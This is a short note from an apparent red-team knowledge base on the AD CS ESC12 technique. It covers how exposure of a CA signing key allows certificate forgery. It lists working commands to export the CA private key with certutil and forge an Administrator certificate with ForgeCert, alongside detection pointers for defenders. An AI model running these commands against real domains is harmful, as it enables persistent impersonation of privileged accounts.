---
note_id: AD-6-04
title: "AD CS ESC12 (CA signing-key exposure)"
type: technique
phase: persist
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, forgecert]
canvas_node_id: c6f58c0c5488
tags: [active-directory, technique, phase/persist, mitre/T1649]
---

# AD CS ESC12 (CA signing-key exposure)

**MITRE:** `T1649`  |  **Phase:** `persist`  |  **Tools:** `certipy`, `forgecert`
> **Detection:** Monitor CA host integrity and private-key access/export, plus trusted certificates not represented in normal CA request records.

---

### Affected object / attribute
**CA server host** + **`EDITF_ATTRIBUTESUBJECTALTNAME2`**.

### Concept (deep)
**Shell access to the CA server** + the ESC6 flag → issue certificates locally or extract the **CA private key**. This is a **physical/host-level compromise**.

### Commands
```bash
# ── On the CA host ───────────────────────────────────────────────────
certutil -backupKey C:\backup
# Then use ForgeCert to forge certificates offline.
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword p \
  --Subject "CN=Administrator" \
  --SubjectAltName administrator@corp.local --NewCertPath admin.pfx
```

### Detection
CertSvc config registry writes; CA key export audit (`certutil -backup`).

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[DCShadow]] *(DC / CA control)*
- **Downstream / Next Steps:** [[M6 - Domain Dominance]] *(YubiHSM/CA)*
- **Related Concepts:** [[Golden certificate (CA key theft)]], [[AD CS ESC7 (CA management rights)]]
- **Tools Used:** [[Certipy]], [[ForgeCert]]
- **Visual Map:** [[AD.canvas]]
